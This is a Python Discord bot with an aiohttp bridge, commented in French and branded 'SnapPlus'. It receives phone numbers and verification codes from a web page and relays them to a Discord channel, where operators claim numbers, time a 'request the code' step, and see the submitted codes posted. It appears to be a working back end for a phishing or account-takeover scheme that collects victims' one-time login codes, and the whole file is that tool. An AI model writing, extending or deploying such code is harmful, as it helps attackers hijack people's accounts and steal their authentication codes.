# bot.py
# pip install discord.py aiohttp aiohttp-cors
# Railway: ajoute Procfile -> web: python bot.py
# Variables: BOT_TOKEN, CHANNEL_ID, BASE_URL

import asyncio
import os
import secrets
import string
import time
from dataclasses import dataclass
from typing import Optional

import aiohttp
from aiohttp import web
import discord
from discord.ext import commands

BOT_TOKEN   = os.getenv("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
CHANNEL_ID  = int(os.getenv("CHANNEL_ID", "0"))
BRIDGE_PORT = int(os.getenv("PORT", os.getenv("BRIDGE_PORT", "8787")))
BASE_URL    = os.getenv("BASE_URL", "http://localhost:3000")
COOLDOWN    = 60  # secondes

# ---------------------------------------------------------------- state
@dataclass
class Session:
    phone: str
    user_id: int
    username: str
    session_id: str
    claimed_by: Optional[int] = None
    message: Optional[discord.Message] = None
    code_sent: bool = False
    cooldown_until: float = 0.0
    invalid: bool = False

SESSIONS: dict[str, Session] = {}

def new_session_id() -> str:
    alphabet = string.ascii_uppercase + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(8))

def operator_for(phone: str) -> str:
    digits = "".join(c for c in phone if c.isdigit())
    if digits.startswith("33"):  return "SFR"
    if digits.startswith("212"): return "Maroc Telecom"
    if digits.startswith("39"):  return "TIM"
    if digits.startswith("1"):   return "T-Mobile"
    if digits.startswith("44"):  return "EE"
    return "Inconnu"

def format_phone(phone: str) -> str:
    d = "".join(c for c in phone if c.isdigit())
    if d.startswith("33"):
        d = d[2:]
    if len(d) == 9:
        return " ".join(d[i:i+2] for i in range(0, 9, 2))
    return phone

# ---------------------------------------------------------------- embed
def build_embed(s: Session) -> discord.Embed:
    color = 0xFF4444 if s.invalid else 0xFFFC00
    claim = f"<@{s.claimed_by}>" if s.claimed_by else "—"
    e = discord.Embed(
        color=color,
        title="📱 Nouveau numéro",
        description=(
            f"**Numéro :** `{format_phone(s.phone)}`\n"
            f"**Utilisateur**\n`@{s.username}`\n"
            f"**Opérateur**\n`{operator_for(s.phone)}`\n"
            f"**Session**\n`{s.session_id}`\n"
            f"**Claim**\n{claim}\n"
            f"**Cooldown site**\n{'✅ Levé' if time.time() >= s.cooldown_until else '⏳ Actif'}\n"
            f"**Code**\n{'✅ Envoyé en MP' if s.code_sent else '⏳ En attente'}"
        ),
    )
    e.set_footer(text="SnapPlus — suivi des activations")
    return e

# ---------------------------------------------------------------- view
class SessionView(discord.ui.View):
    def __init__(self, session_id: str):
        super().__init__(timeout=None)
        self.session_id = session_id

    def _s(self) -> Optional[Session]:
        return SESSIONS.get(self.session_id)

    @discord.ui.button(label="🎯 Claim", style=discord.ButtonStyle.success, custom_id="sp_claim")
    async def claim(self, itx: discord.Interaction, button: discord.ui.Button):
        s = self._s()
        if not s or s.invalid:
            return await itx.response.send_message("Session invalide.", ephemeral=True)
        s.claimed_by = itx.user.id
        if s.message:
            await s.message.edit(embed=build_embed(s), view=self)
        await itx.response.send_message(f"✅ Claim enregistré : {itx.user.mention}", ephemeral=True)

    @discord.ui.button(label="📩 Demander le code", style=discord.ButtonStyle.primary, custom_id="sp_code")
    async def ask_code(self, itx: discord.Interaction, button: discord.ui.Button):
        s = self._s()
        if not s or s.invalid:
            return await itx.response.send_message("Session invalide.", ephemeral=True)
        if s.claimed_by and itx.user.id != s.claimed_by:
            return await itx.response.send_message("Pas ton numéro.", ephemeral=True)
        now = time.time()
        if now < s.cooldown_until:
            left = int(s.cooldown_until - now)
            return await itx.response.send_message(
                f"⏳ Attends encore **{left}s** avant de demander le code.", ephemeral=True
            )
        s.cooldown_until = now + COOLDOWN
        if s.message:
            await s.message.edit(embed=build_embed(s), view=self)
        await itx.response.send_message(
            "⏳ Attends **1 minute**, le code arrive en MP automatiquement.", ephemeral=True
        )
        asyncio.create_task(self._deliver_after_cooldown(itx.user, s, COOLDOWN))

    async def _deliver_after_cooldown(self, user: discord.User, s: Session, wait: int):
        await asyncio.sleep(wait)
        s.code_sent = True
        try:
            await user.send(
                f"📩 **Ton code est prêt** pour `{format_phone(s.phone)}`.\n"
                f"Renseigne-le ici : {BASE_URL}/code/{s.session_id}"
            )
        except discord.Forbidden:
            pass
        if s.message:
            await s.message.edit(embed=build_embed(s), view=self)

    @discord.ui.button(label="📋 Copier le numéro", style=discord.ButtonStyle.secondary, custom_id="sp_copy")
    async def copy(self, itx: discord.Interaction, button: discord.ui.Button):
        s = self._s()
        if not s:
            return await itx.response.send_message("Session introuvable.", ephemeral=True)
        await itx.response.send_message(f"`{format_phone(s.phone)}`", ephemeral=True)

    @discord.ui.button(label="🚫 Numéro invalide", style=discord.ButtonStyle.danger, custom_id="sp_invalid")
    async def invalid(self, itx: discord.Interaction, button: discord.ui.Button):
        s = self._s()
        if not s:
            return await itx.response.send_message("Session introuvable.", ephemeral=True)
        s.invalid = True
        if s.message:
            await s.message.edit(embed=build_embed(s), view=self)
        await itx.response.send_message("🚫 Session marquée invalide.", ephemeral=True)

# ---------------------------------------------------------------- bot
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"[bot] logged in as {bot.user}")
    for sid in SESSIONS:
        bot.add_view(SessionView(sid))

# ---------------------------------------------------------------- HTTP bridge
async def handle_new_number(request: web.Request) -> web.Response:
    try:
        data = await request.json()
    except Exception:
        return web.json_response({"ok": False, "error": "bad_json"}, status=400)

    phone    = str(data.get("phone", "")).strip()
    username = str(data.get("username", "anon")).strip() or "anon"
    code     = str(data.get("code", "")).strip()

    if len("".join(c for c in phone if c.isdigit())) < 7:
        return web.json_response({"ok": False, "error": "bad_phone"}, status=400)

    # If a code is provided, it's the final step — log it to channel
    if code:
        channel = bot.get_channel(CHANNEL_ID)
        if channel:
            await channel.send(
                f"🔐 **Code reçu** de `@{username}` : `{code}`"
            )
        return web.json_response({"ok": True, "final": True})

    sid = new_session_id()
    s = Session(phone=phone, user_id=0, username=username, session_id=sid)
    SESSIONS[sid] = s
    bot.add_view(SessionView(sid))

    channel = bot.get_channel(CHANNEL_ID)
    if channel is None:
        return web.json_response({"ok": False, "error": "no_channel"}, status=500)

    try:
        msg = await channel.send(embed=build_embed(s), view=SessionView(sid))
        s.message = msg
    except Exception as e:
        return web.json_response({"ok": False, "error": str(e)}, status=500)

    return web.json_response({"ok": True, "session": sid, "cooldown": COOLDOWN})

@web.middleware
async def cors_mw(request, handler):
    if request.method == "OPTIONS":
        resp = web.Response()
    else:
        resp = await handler(request)
    resp.headers["Access-Control-Allow-Origin"]  = "*"
    resp.headers["Access-Control-Allow-Methods"] = "POST, GET, OPTIONS"
    resp.headers["Access-Control-Allow-Headers"] = "Content-Type"
    return resp

async def start_http():
    app = web.Application(middlewares=[cors_mw])
    app.router.add_post("/api/new-number", handle_new_number)
    app.router.add_get("/health", lambda r: web.json_response({"ok": True}))
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", BRIDGE_PORT)
    await site.start()
    print(f"[bridge] listening on :{BRIDGE_PORT}")

async def main():
    async with bot:
        await start_http()
        await bot.start(BOT_TOKEN)

if __name__ == "__main__":
    asyncio.run(main())
